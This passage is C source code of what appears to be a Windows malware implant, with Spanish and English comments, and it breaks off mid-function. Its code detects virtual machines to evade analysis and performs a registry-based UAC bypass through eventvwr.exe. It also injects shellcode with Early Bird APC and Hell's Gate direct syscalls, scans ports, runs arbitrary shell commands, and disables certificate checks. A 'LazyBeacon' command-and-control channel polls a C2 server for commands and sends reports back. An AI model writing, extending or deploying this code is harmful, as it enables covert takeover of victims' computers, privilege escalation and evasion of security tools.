                char vendor[256] = {0};
                if (descriptor.VendorIdOffset) {
                    strcpy(vendor, (char*)&((BYTE*)&descriptor)[descriptor.VendorIdOffset]);
                    strlwr(vendor);
                    if (strstr(vendor, "vmware") || strstr(vendor, "virtual") || strstr(vendor, "qemu")) {
                        CloseHandle(h);
                        return TRUE;
                    }
                }
            }
            CloseHandle(h);
        }
    }

    return FALSE;
}

void tryPrivilegeEscalation() {
    printf("[*] Privilege escalation not implemented.\n");
    fflush(stdout);
}

BOOL executeUACBypass(const char* payloadPath) {
    printf("[*] Attempting UAC bypass via eventvwr.exe...\n");
    fflush(stdout);
    // Ruta del payload
    char fullPayloadPath[MAX_PATH];
    if (!GetFullPathNameA(payloadPath, MAX_PATH, fullPayloadPath, NULL)) {
        printf("[-] Failed to get full path of payload.\n");
        return FALSE;
    }

    // Claves del registro
    const char* regKey = "Environment";
    const char* regValue = "windir";
    const char* maliciousCmd = "\\\\??\\\\C:\\\\Windows\\\\System32\\\\cmd.exe /k %windir%";

    // Escribir en HKCU\Environment\windir
    HKEY hKey;
    if (RegOpenKeyA(HKEY_CURRENT_USER, regKey, &hKey) != ERROR_SUCCESS) {
        printf("[-] Failed to open HKCU\\\\Environment.\n");
        return FALSE;
    }

    if (RegSetValueExA(hKey, regValue, 0, REG_SZ, (BYTE*)fullPayloadPath, strlen(fullPayloadPath)) != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        printf("[-] Failed to set registry value.\n");
        return FALSE;
    }
    RegCloseKey(hKey);

    // Ejecutar eventvwr.exe (se auto-eleva si el usuario es admin)
    SHELLEXECUTEINFOA sei = {0};
    sei.cbSize = sizeof(sei);
    sei.fMask = SEE_MASK_NOCLOSEPROCESS;
    sei.lpVerb = "runas";
    sei.lpFile = "eventvwr.exe";
    sei.nShow = SW_HIDE;

    if (!ShellExecuteExA(&sei)) {
        printf("[-] Failed to execute eventvwr.exe.\n");
        return FALSE;
    }

    // Esperar un poco
    Sleep(2000);

    // Limpiar
    RegOpenKeyA(HKEY_CURRENT_USER, regKey, &hKey);
    RegDeleteValueA(hKey, regValue);
    RegCloseKey(hKey);

    printf("[+] UAC bypass attempt completed.\n");
    return TRUE;
}
void scanPort(void* arg) {
    PortResult* result = (PortResult*)arg;

    // Initialize Winsock
    WSADATA wsaData;
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        // If startup fails, return.
        return;
    }

    // Create a socket
    SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) {
        WSACleanup();
        return;
    }

    // Set up the target address
    SOCKADDR_IN sa;
    sa.sin_family = AF_INET;
    sa.sin_port = htons(result->port);
    inet_pton(AF_INET, result->ip, &sa.sin_addr);

    // Attempt to connect with a 1-second timeout
    unsigned long blocking_mode = 1; // 1 for non-blocking
    ioctlsocket(s, FIONBIO, &blocking_mode);
    connect(s, (SOCKADDR*)&sa, sizeof(sa));

    // Check socket status for 1 second
    fd_set write_set;
    FD_ZERO(&write_set);
    FD_SET(s, &write_set);
    TIMEVAL timeout;
    timeout.tv_sec = 1;
    timeout.tv_usec = 0;

    if (select(0, NULL, &write_set, NULL, &timeout) > 0) {
        int so_error;
        int len = sizeof(so_error);
        getsockopt(s, SOL_SOCKET, SO_ERROR, (char*)&so_error, &len);
        if (so_error == 0) {
            // Connection successful
            result->open = TRUE;
        }
    }

    // Clean up
    closesocket(s);
    WSACleanup();
}
// PortScanner.c
void PortScanner(char* targetIP, int* ports, int numPorts) {
    printf("[*] Scanning ports on %s...\n", targetIP);
    fflush(stdout);
    
    HANDLE hThreads[64];
    PortResult results[64];
    int threadCount = 0;
    
    // Limpiar resultados anteriores
    if (portScanResults) {
        free(portScanResults);
    }
    portScanResults = (char*)malloc(4096);
    if (!portScanResults) return;
    portScanResults[0] = '\0';
    
    // Crear threads para cada puerto
    for (int i = 0; i < numPorts && i < 64; i++) {
        strcpy(results[threadCount].ip, targetIP);
        results[threadCount].port = ports[i];
        results[threadCount].open = FALSE;
        
        hThreads[threadCount] = (HANDLE)_beginthread(scanPort, 0, &results[threadCount]);
        if (hThreads[threadCount] != (HANDLE)-1) {
            threadCount++;
        }
    }
    
    // Esperar a que todos los threads terminen
    WaitForMultipleObjects(threadCount, hThreads, TRUE, 5000);
    
    // Recopilar resultados
    for (int i = 0; i < threadCount; i++) {
        if (results[i].open) {
            char temp[64];
            snprintf(temp, sizeof(temp), "%s:%d", results[i].ip, results[i].port);
            if (strlen(portScanResults) > 0) strcat(portScanResults, ",");
            strcat(portScanResults, temp);
            printf("[+] Port %d open on %s\n", results[i].port, results[i].ip);
        }
    }
    
    printf("[*] Scan completed. Open ports: %s\n", portScanResults);
}

void PortScannerWrapper(void* arg) {
    PortScannerArgs* args = (PortScannerArgs*)arg;
    
    // Hacer copia local porque el argumento puede desaparecer
    char ip[32];
    int ports[64];
    int numPorts = args->numPorts;
    strcpy(ip, args->targetIP);
    memcpy(ports, args->ports, numPorts * sizeof(int));
    
    free(args); // fue malloc'ed antes de _beginthread

    // Now call the real function
    PortScanner(ip, ports, numPorts);
}

// =================================================================================================
// Early Bird APC Injection
// =================================================================================================



// === EARLY BIRD + SYSCALL INJECTION ===
BOOL EarlyBirdInject(unsigned char* shellcode, int shellcode_len) {
    if (anti_analysis()) {
        printf("[-] Analysis environment detected. Exiting.\n");
        fflush(stdout);
        return FALSE;
    }
    STARTUPINFOA si = {0};
    PROCESS_INFORMATION pi = {0};
    si.cb = sizeof(STARTUPINFOA);

    printf("[*] Intentando crear proceso: %s\n", OBF_TARGET_PROCESS);
    fflush(stdout);

    if (!CreateProcessA(
        (char*)OBF_TARGET_PROCESS,
        NULL,
        NULL,
        NULL,
        FALSE,
        CREATE_SUSPENDED,
        NULL,
        NULL,
        &si,
        &pi
    )) {
        DWORD err = GetLastError();
        printf("[-] CreateProcessA failed for %s: %lu\n", OBF_TARGET_PROCESS, err);
        fflush(stdout);

        return FALSE;
    }

    printf("[+] Proceso suspendido creado: PID=%lu\n", pi.dwProcessId);
    fflush(stdout);

    HANDLE hProcess = pi.hProcess;
    HANDLE hThread = pi.hThread;

    HMODULE ntdll = GetNtdllBase();
    if (!ntdll) {
        printf("[-] No se pudo obtener ntdll.dll\n");
        fflush(stdout);

        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    PVOID pNtAllocateVirtualMemory = GetProcAddress(ntdll, "NtAllocateVirtualMemory");
    PVOID pNtWriteVirtualMemory   = GetProcAddress(ntdll, "NtWriteVirtualMemory");
    PVOID pNtQueueApcThread       = GetProcAddress(ntdll, "NtQueueApcThread");
    PVOID pNtResumeThread         = GetProcAddress(ntdll, "NtResumeThread");
    PVOID pNtProtectVirtualMemory = GetProcAddress(ntdll, "NtProtectVirtualMemory");

    if (!pNtAllocateVirtualMemory || !pNtWriteVirtualMemory || !pNtQueueApcThread || !pNtResumeThread) {
        printf("[-] No se pudieron obtener funciones de ntdll\n");
        fflush(stdout);

        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    DWORD ssn_alloc = GetSyscallNumber(pNtAllocateVirtualMemory);
    DWORD ssn_write = GetSyscallNumber(pNtWriteVirtualMemory);
    DWORD ssn_apc   = GetSyscallNumber(pNtQueueApcThread);
    DWORD ssn_resume = GetSyscallNumber(pNtResumeThread);
    DWORD ssn_protect = GetSyscallNumber(pNtProtectVirtualMemory);

    if (!ssn_alloc || !ssn_write || !ssn_apc || !ssn_resume) {
        printf("[-] Could not obtain SSN for some function\n");
        fflush(stdout);

        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    SIZE_T size = (shellcode_len + 4095) & ~4095;
    LPVOID pRemoteMem = NULL;

    // NtAllocateVirtualMemory (syscall)
    HellsGate(ssn_alloc);
    NTSTATUS status = HellDescent(
        (DWORD64)hProcess,
        (DWORD64)&pRemoteMem,
        0,
        (DWORD64)&size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );
    if (status != STATUS_SUCCESS) {
        printf("[-] NtAllocateVirtualMemory failed: 0x%08lX\n", (unsigned long)status);
        fflush(stdout);

        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    printf("[+] Memoria remota asignada: 0x%p\n", pRemoteMem);
    fflush(stdout);
    Sleep(GetJitteredSleep(SLEEP_BASE));
    // WriteProcessMemory_Unhooked
    if (!WriteProcessMemory_Unhooked(hProcess, pRemoteMem, shellcode, shellcode_len, NULL)) {
        printf("[-] WriteProcessMemory_Unhooked failed: %lu\n", GetLastError());
        fflush(stdout);

        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    printf("[+] Shellcode escrito en proceso remoto.\n");
    fflush(stdout);

    
    // NtProtectVirtualMemory: prefer the tprtdll stub, then the ntdll-on-disk
    // stub, then the Win32 fallback.
    ULONG oldProtect = 0;
    if (TprtStubForCall(ssn_protect)) {
        HellsGate(ssn_protect);
        NTSTATUS tprtStatus = HellDescent(
            (DWORD64)hProcess,
            (DWORD64)&pRemoteMem,
            (DWORD64)&size,
            PAGE_EXECUTE_READ,
            (DWORD64)&oldProtect,
            0
        );
        if (!NT_SUCCESS(tprtStatus)) {
            printf("[-] NtProtectVirtualMemory (tprtdll) failed: 0x%08X\n", tprtStatus);
            fflush(stdout);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return FALSE;
        }
    } else if (g_pNtProtectVirtualMemoryUnhooked) {
        NTSTATUS status = g_pNtProtectVirtualMemoryUnhooked(
            hProcess,
            &pRemoteMem,
            &size,
            PAGE_EXECUTE_READ,
            &oldProtect
        );
        if (!NT_SUCCESS(status)) {
            printf("[-] NtProtectVirtualMemory unhooked failed: 0x%08X\n", status);
            fflush(stdout);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return FALSE;
        }
    } else {
        // Fallback
        if (!VirtualProtectEx(hProcess, pRemoteMem, size, PAGE_EXECUTE_READ, &oldProtect)) {
            printf("[-] VirtualProtectEx failed: %lu\n", GetLastError());
            fflush(stdout);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return FALSE;
        }
    }
    printf("[+] Protection changed to PAGE_EXECUTE_READ.\n");
    fflush(stdout);

    // NtQueueApcThread (syscall)
    HellsGate(ssn_apc);
    status = HellDescent(
        (DWORD64)hThread,
        (DWORD64)pRemoteMem,
        0, 0, 0, 0
    );
    if (status != STATUS_SUCCESS) {
        printf("[-] NtQueueApcThread failed: 0x%08lX\n", (unsigned long)status);
        fflush(stdout);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    printf("[+] APC enqueued via NtQueueApcThread.\n");
    fflush(stdout);

    // NtResumeThread unhooked
    DWORD suspendCount;
    if (g_pNtResumeThreadUnhooked) {
        status = g_pNtResumeThreadUnhooked(hThread, &suspendCount);
        if (!NT_SUCCESS(status)) {
            printf("[-] NtResumeThread unhooked failed: 0x%08X\n", status);
            fflush(stdout);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return FALSE;
        }
    } else {
        // Fallback to Hell's Gate if the stub is not available
        HellsGate(ssn_resume);
        status = HellDescent(
            (DWORD64)hThread,
            (DWORD64)&suspendCount,
            0, 0, 0, 0
        );
        if (!NT_SUCCESS(status)) {
            printf("[-] NtResumeThread (Hell's Gate) failed: 0x%08X\n", status);
            fflush(stdout);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return FALSE;
        }
    }
    if (status != STATUS_SUCCESS) {
        printf("[-] NtResumeThread failed: 0x%08lX\n", (unsigned long)status);
        fflush(stdout);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    printf("[+] Thread resumed. Payload running.\n");
    fflush(stdout);

    CloseHandle(hThread);
    CloseHandle(hProcess);
    return TRUE;
}


PacketEncryptionContext* init_aes_context(const char* key_hex) {
    printf("[*] packetencryptioncontext...\n");
    fflush(stdout);
    PacketEncryptionContext* ctx = (PacketEncryptionContext*)malloc(sizeof(PacketEncryptionContext));
    if (!ctx) return NULL;

    // Convertir hex a bytes
    for (int i = 0; i < 64; i += 2) {
        char byte_str[3] = { key_hex[i], key_hex[i+1], '\0' };
        ctx->Key[i/2] = (uint8_t)strtol(byte_str, NULL, 16);
    }

    ctx->Valid = 1;
    ctx->Enabled = 1;
    return ctx;
}

// retry_http_request.c
char* retry_http_request(const char* url, const char* method, const char* data, int max_retries) {
    printf("[*] retry_http_request...\n");
    fflush(stdout);
    printf("[*] Enviando %s a: %s\n", method, url);
    if (data) {
        printf("[*] Datos a enviar (encriptados): %s\n", data);
    }
    fflush(stdout);
    
    for (int attempt = 0; attempt < max_retries; attempt++) {
        printf("[*] Intento %d/%d\n", attempt + 1, max_retries);
        fflush(stdout);
        
        HINTERNET hSession = WinHttpOpen(USER_AGENT,
            WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
            WINHTTP_NO_PROXY_NAME,
            WINHTTP_NO_PROXY_BYPASS,
            0);
        if (!hSession) {
            printf("[-] Error creating WinHTTP session\n");
            fflush(stdout);
            Sleep(1000);
            continue;
        }

        // Parse URL - mejorado para manejar https/http
        char host[256], path[512];
        int port = 443; // Default HTTPS
        const char* host_start = url;
        
        if (strstr(url, "https://")) {
            host_start = url + 8;
            port = 443;
        } else if (strstr(url, "http://")) {
            host_start = url + 7;
            port = 80;
        }
        
        const char* path_start = strchr(host_start, '/');
        const char* port_start = strchr(host_start, ':');
        
        if (port_start && (!path_start || port_start < path_start)) {
            // Hay puerto especificado
            int host_len = port_start - host_start;
            strncpy(host, host_start, host_len);
            host[host_len] = '\0';
            port = atoi(port_start + 1);
            if (path_start) {
                strcpy(path, path_start);
            } else {
                strcpy(path, "/");
            }
        } else if (path_start) {
            int host_len = path_start - host_start;
            strncpy(host, host_start, host_len);
            host[host_len] = '\0';
            strcpy(path, path_start);
        } else {
            strcpy(host, host_start);
            strcpy(path, "/");
        }

        printf("[D] Host: %s, Puerto: %d, Path: %s\n", host, port, path);
        fflush(stdout);

        HINTERNET hConnect = WinHttpConnect(hSession, UTF8ToWide(host), port, 0);
        if (!hConnect) {
            printf("[-] Error conectando a %s:%d\n", host, port);
            fflush(stdout);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        DWORD request_flags = 0;
        if (port == 443 || strstr(url, "https://")) {
            request_flags = WINHTTP_FLAG_SECURE;
        }

        HINTERNET hRequest = WinHttpOpenRequest(hConnect,
            UTF8ToWide(method),
            UTF8ToWide(path),
            NULL,
            WINHTTP_NO_REFERER,
            WINHTTP_DEFAULT_ACCEPT_TYPES,
            request_flags);

        if (!hRequest) {
            printf("[-] Error creando request\n");
            fflush(stdout);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        // Configurar flags de seguridad para HTTPS
        if (request_flags & WINHTTP_FLAG_SECURE) {
            DWORD flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                          SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                          SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                          SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;

            if (!WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags))) {
                printf("[-] Error configurando flags SSL\n");
                fflush(stdout);
            }
        }

        // Add headers
        BOOL headers_ok = TRUE;
        if (data && strlen(data) > 0) {
            if (!WinHttpAddRequestHeaders(hRequest,
                L"Content-Type: application/octet-stream\r\n",
                -1,
                WINHTTP_ADDREQ_FLAG_REPLACE | WINHTTP_ADDREQ_FLAG_ADD)) {
                DWORD err = GetLastError(); 
                printf("[-] Failed to add Content-Type, Error: %lu\n", err);
                fflush(stdout);
                headers_ok = FALSE;
            }
            printf("[D] Primeros 20 bytes del cuerpo: %.*s\n", 
                   (int)(strlen(data) > 20 ? 20 : strlen(data)), data);
            fflush(stdout);
        }

        if (!headers_ok) {
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        // Enviar solicitud
        DWORD data_length = data ? strlen(data) : 0;
        BOOL sent = WinHttpSendRequest(hRequest,
            WINHTTP_NO_ADDITIONAL_HEADERS, 0,
            (void*)data, data_length,
            data_length, 0);

        if (!sent) {
            DWORD error = GetLastError();
            printf("[-] WinHttpSendRequest failed, Code: %lu\n", error);
            switch(error) {
                case ERROR_WINHTTP_SECURE_FAILURE:       
                    printf("   -> Fallo SSL\n"); 
                    break;
                case ERROR_NOT_ENOUGH_MEMORY:            
                    printf("   -> Memoria insuficiente\n"); 
                    break;
                case ERROR_INVALID_PARAMETER:            
                    printf("   -> Invalid parameter\n"); 
                    break;
                case ERROR_WINHTTP_CANNOT_CONNECT:
                    printf("   -> No se puede conectar al servidor\n");
                    break;
                case ERROR_WINHTTP_TIMEOUT:
                    printf("   -> Connection timeout\n");
                    break;
                case ERROR_WINHTTP_NAME_NOT_RESOLVED:
                    printf("   -> No se pudo resolver el nombre del host\n");
                    break;
                case 12030: // ERROR_INTERNET_CONNECTION_ABORTED
                    printf("   -> Connection aborted\n");
                    break;
                default: 
                    printf("   -> Error desconocido: %lu\n", error);
            }
            fflush(stdout);
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        if (!WinHttpReceiveResponse(hRequest, NULL)) {
            DWORD error = GetLastError();
            printf("[-] WinHttpReceiveResponse failed, Error: %lu\n", error);
            fflush(stdout);
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            Sleep(1000);
            continue;
        }

        // Get HTTP status code
        DWORD statusCode = 0;
        DWORD statusCodeSize = sizeof(statusCode);
        if (WinHttpQueryHeaders(hRequest,
            WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
            NULL, &statusCode, &statusCodeSize, NULL)) {
            printf("[+] HTTP status code: %lu\n", statusCode);
            fflush(stdout);
        }

        // Leer respuesta
        char* response = NULL;
        DWORD totalSize = 0;
        DWORD bytesRead;
        char chunk[4096];

        do {
            if (!WinHttpReadData(hRequest, chunk, sizeof(chunk) - 1, &bytesRead)) {
                printf("[-] Error leyendo datos\n");
                fflush(stdout);
                break;
            }
            if (bytesRead == 0) break;
            
            if (totalSize + bytesRead > MAX_RESPONSE_SIZE) {
                printf("[-] Response exceeds MAX_RESPONSE_SIZE\n");
                fflush(stdout);
                free(response);
                response = NULL;
                break;
            }
            char* newBuffer = realloc(response, totalSize + bytesRead + 1);
            if (!newBuffer) {
                printf("[-] Error realocando memoria\n");
                fflush(stdout);
                if (response) free(response);
                response = NULL;
                break;
            }
            response = newBuffer;
            memcpy(response + totalSize, chunk, bytesRead);
            totalSize += bytesRead;
        } while (bytesRead > 0);

        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);

        if (response) {
            response[totalSize] = '\0';
            printf("[+] Respuesta recibida (%lu bytes)\n", totalSize);
            printf("[D] Primeros 100 bytes de respuesta: %.*s\n", 
                   (int)(totalSize > 100 ? 100 : totalSize), response);
            fflush(stdout);
            return response; // Success!
        } else {
            printf("[-] No se pudo leer la respuesta en intento %d\n", attempt + 1);
            fflush(stdout);
        }
        
        if (attempt < max_retries - 1) {
            printf("[*] Reintentando en 1 segundo...\n");
            fflush(stdout);
            Sleep(1000);
        }
    }

    printf("[-] Todos los intentos fallaron\n");
    fflush(stdout);
    return NULL;
}

// exec_cmd.c
char* exec_cmd(const char* cmd) {
    printf("[*] exec_cmd...\n");
    fflush(stdout);
    FILE* fp = _popen(cmd, "r");
    if (!fp) return NULL;

    char* output = NULL;
    size_t size = 0;
    char buffer[4096];
    while (fgets(buffer, sizeof(buffer), fp)) {
        size_t len = strlen(buffer);
        char* newOut = realloc(output, size + len + 1);
        if (newOut) {
            output = newOut;
            strcpy(output + size, buffer);
            size += len;
        }
    }
    _pclose(fp);
    return output;
}


// =================================================================================================
// C2 Communication & File Download
// =================================================================================================


// LazyBeacon/2 hybrid post-quantum transport (X25519 + ML-KEM-768 + AES-256-GCM).
typedef struct {
    unsigned char *data;
    size_t len;
    int status;
} lb2_http_resp_t;

static lb2_client_t g_lb2_client;
static lb2_session_keys_t g_lb2_keys;
static lb2_replay_t g_lb2_replay;
static uint64_t g_lb2_counter = 1;
static int g_lb2_ready = 0;
static char g_lb2_session_id[256] = "";

static lb2_http_resp_t lb2_http_request(const char *url, const char *method,
                                        const unsigned char *body, size_t body_len,
                                        int with_session) {
    lb2_http_resp_t out = {0};
    char host[256] = {0};
    char path[768] = {0};
    int port = 443;
    int secure = 0;
    const char *host_start = url;
    if (strncmp(url, "https://", 8) == 0) {
        host_start = url + 8; port = 443; secure = 1;
    } else if (strncmp(url, "http://", 7) == 0) {
        host_start = url + 7; port = 80; secure = 0;
    }
    const char *path_start = strchr(host_start, '/');
    const char *port_start = strchr(host_start, ':');
    if (port_start && (!path_start || port_start < path_start)) {
        size_t hl = (size_t)(port_start - host_start);
        if (hl >= sizeof(host)) return out;
        memcpy(host, host_start, hl); host[hl] = '\0';
        port = atoi(port_start + 1);
        if (path_start) { snprintf(path, sizeof(path), "%s", path_start); }
        else { snprintf(path, sizeof(path), "/"); }
    } else if (path_start) {
        size_t hl = (size_t)(path_start - host_start);
        if (hl >= sizeof(host)) return out;
        memcpy(host, host_start, hl); host[hl] = '\0';
        snprintf(path, sizeof(path), "%s", path_start);
    } else {
        snprintf(host, sizeof(host), "%s", host_start);
        snprintf(path, sizeof(path), "/");
    }
    HINTERNET hSession = WinHttpOpen(USER_AGENT, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
                                     WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return out;
    WCHAR *whost = UTF8ToWide(host);
    HINTERNET hConnect = WinHttpConnect(hSession, whost, (INTERNET_PORT)port, 0);
    free(whost);
    if (!hConnect) { WinHttpCloseHandle(hSession); return out; }
    DWORD req_flags = secure ? WINHTTP_FLAG_SECURE : 0;
    WCHAR *wmethod = UTF8ToWide(method);
    WCHAR *wpath = UTF8ToWide(path);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, wmethod, wpath, NULL,
                                            WINHTTP_NO_REFERER,
                                            WINHTTP_DEFAULT_ACCEPT_TYPES, req_flags);
    free(wmethod); free(wpath);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return out; }
    if (secure) {
        DWORD flags = SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
                      SECURITY_FLAG_IGNORE_CERT_DATE_INVALID |
                      SECURITY_FLAG_IGNORE_UNKNOWN_CA |
                      SECURITY_FLAG_IGNORE_CERT_WRONG_USAGE;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &flags, sizeof(flags));
    }
    WCHAR headers[768] = L"";
    if (strcmp(method, "POST") == 0)
        wcscpy(headers, L"Content-Type: application/octet-stream\r\n");
    if (with_session && g_lb2_session_id[0] &&
        lb2_session_id_valid(g_lb2_session_id, strlen(g_lb2_session_id))) {
        WCHAR wsid[256];
        MultiByteToWideChar(CP_UTF8, 0, g_lb2_session_id, -1, wsid, (int)(sizeof(wsid)/sizeof(WCHAR)));
        wcscat(headers, L"X-LazyBeacon-Session: ");
        wcscat(headers, wsid);
        wcscat(headers, L"\r\n");
    }
    BOOL sent = WinHttpSendRequest(hRequest,
        headers[0] ? headers : WINHTTP_NO_ADDITIONAL_HEADERS,
        headers[0] ? (DWORD)-1 : 0,
        (LPVOID)body, (DWORD)body_len, (DWORD)body_len, 0);
    if (!sent || !WinHttpReceiveResponse(hRequest, NULL)) {
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return out;
    }
    DWORD status = 0; DWORD status_size = sizeof(status);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        NULL, &status, &status_size, NULL);
    unsigned char *resp = NULL;
    size_t total = 0;
    DWORD got = 0;
    unsigned char chunk[8192];
    do {
        got = 0;
        if (!WinHttpReadData(hRequest, chunk, sizeof(chunk), &got)) break;
        if (got == 0) break;
        if (total + got > LB2_MAX_FRAME + LB2_HEADER_BYTES + LB2_TAG_BYTES) {
            free(resp); resp = NULL; total = 0; break;
        }
        unsigned char *next = (unsigned char *)realloc(resp, total + got + 1);
        if (!next) { free(resp); resp = NULL; total = 0; break; }
        resp = next;
        memcpy(resp + total, chunk, got);
        total += got;
    } while (got > 0);
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    if (resp) resp[total] = '\0';
    out.data = resp;
    out.len = total;
    out.status = (int)status;
    return out;
}

static int lb2_ensure_session(void) {
    if (g_lb2_ready) return 0;
    if (lb2_client_init(&g_lb2_client) != 0) return -1;
    const char *hello = NULL; size_t hello_len = 0;
    if (lb2_client_hello(&g_lb2_client, &hello, &hello_len) != 0 || !hello) return -1;
    char url[512];
    snprintf(url, sizeof(url), "%s/api/beacon/handshake", C2_URL);
    lb2_http_resp_t resp = lb2_http_request(url, "POST", (const unsigned char *)hello, hello_len, 0);
    if (!resp.data || resp.len == 0) { free(resp.data); return -1; }
    const char *val = NULL; size_t vlen = 0;
    if (lb2_json_field((const char *)resp.data, resp.len, "reply_b64", &val, &vlen) != 0 || vlen > 20000) {
        free(resp.data); return -1;
    }
    char *reply_b64 = (char *)malloc(vlen + 1);
    if (!reply_b64) { free(resp.data); return -1; }
    memcpy(reply_b64, val, vlen); reply_b64[vlen] = '\0';
    val = NULL; vlen = 0;
    if (lb2_json_field((const char *)resp.data, resp.len, "session_id", &val, &vlen) != 0 ||
        vlen == 0 || vlen >= sizeof(g_lb2_session_id) || !lb2_session_id_valid(val, vlen)) {
        free(reply_b64); free(resp.data); return -1;
    }
    memcpy(g_lb2_session_id, val, vlen); g_lb2_session_id[vlen] = '\0';
    free(resp.data);
    size_t reply_len = 0;
    char *reply = base64_decode(reply_b64, &reply_len);
    free(reply_b64);
    if (!reply || reply_len == 0) { free(reply); return -1; }
    int rc = lb2_client_finish(&g_lb2_client, reply, reply_len, &g_lb2_keys);
    free(reply);
    if (rc != 0) return -1;
    lb2_replay_init(&g_lb2_replay);
    g_lb2_counter = lb2_random_counter();
    g_lb2_ready = 1;
    return 0;
}

static char *lb2_get_remote_command(void) {
    if (lb2_ensure_session() != 0) return NULL;
    char url[512];
    snprintf(url, sizeof(url), "%s/api/lazybeacon/poll/%s", C2_URL, g_client_id);
    lb2_http_resp_t resp = lb2_http_request(url, "GET", NULL, 0, 1);
    if (!resp.data || resp.len < LB2_HEADER_BYTES + LB2_TAG_BYTES) { free(resp.data); return NULL; }
    size_t cap = resp.len + 1;
    char *plain = (char *)malloc(cap);
    if (!plain) { free(resp.data); return NULL; }
    size_t plen = 0;
    int rc = lb2_open(&g_lb2_keys, 1, resp.data, resp.len, NULL, 0, &g_lb2_replay,
                      (unsigned char *)plain, cap, &plen);
    free(resp.data);
    if (rc != 0) { free(plain); g_lb2_ready = 0; return NULL; }
    plain[plen] = '\0';
    if (plen == 0) { free(plain); return NULL; }
    return plain;
}

static int lb2_send_report(const char *json_str) {
    if (!json_str || lb2_ensure_session() != 0) return -1;
    size_t jl = strlen(json_str);
    size_t cap = jl + 128;
    unsigned char *sealed = (unsigned char *)malloc(cap);
    size_t slen = 0;
    if (!sealed || lb2_seal(&g_lb2_keys, 0, g_lb2_counter++, (const unsigned char *)json_str,
                            jl, NULL, 0, sealed, cap, &slen) != 0) {
        free(sealed); return -1;
    }
    char url[512];
    snprintf(url, sizeof(url), "%s/api/lazybeacon/report/%s", C2_URL, g_client_id);
    lb2_http_resp_t resp = lb2_http_request(url, "POST", sealed, slen, 1);
    int ok = (resp.status == 200) ? 0 : -1;
    free(resp.data);
    free(sealed);
    return ok;
}

char* GetC2Command(const char* host, const char* path) {
    (void)host;
    (void)path;
    return lb2_get_remote_command();
}

unsigned char* DownloadToBuffer(const char* url, DWORD* fileSize) {
    *fileSize = 0; 

    HINTERNET hSession = WinHttpOpen(
        USER_AGENT,
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS,
        0
    );
    if (!hSession) return NULL;

    // ----- parsear URL (host, optional :port, path) -----
    char host[256] = {0};
    char path[512] = {0};
    int url_port = 443;
    const char* host_start = strstr(url, "://");
    int is_https = host_start != NULL;
    if (host_start) {
        is_https = (strncmp(url, "https", 5) == 0);
        host_start += 3;
    } else {
        is_https = 0;
        url_port = 80;
        host_start = url;
    }
    const char* path_start = strchr(host_start, '/');
    const char* port_start = strchr(host_start, ':');
    if (path_start && port_start && port_start < path_start) {
        strncpy(host, host_start, port_start - host_start);
        url_port = atoi(port_start + 1);
        if (url_port <= 0 || url_port > 65535) url_port = is_https ? 443 : 80;
        strncpy(path, path_start, sizeof(path) - 1);
    } else if (path_start) {
        strncpy(host, host_start, path_start - host_start);
        strncpy(path, path_start, sizeof(path) - 1);
    } else {
        strncpy(host, host_start, sizeof(host) - 1);
        strcpy(path, "/");
    }
    if (url_port == 443 && !is_https) url_port = 80;
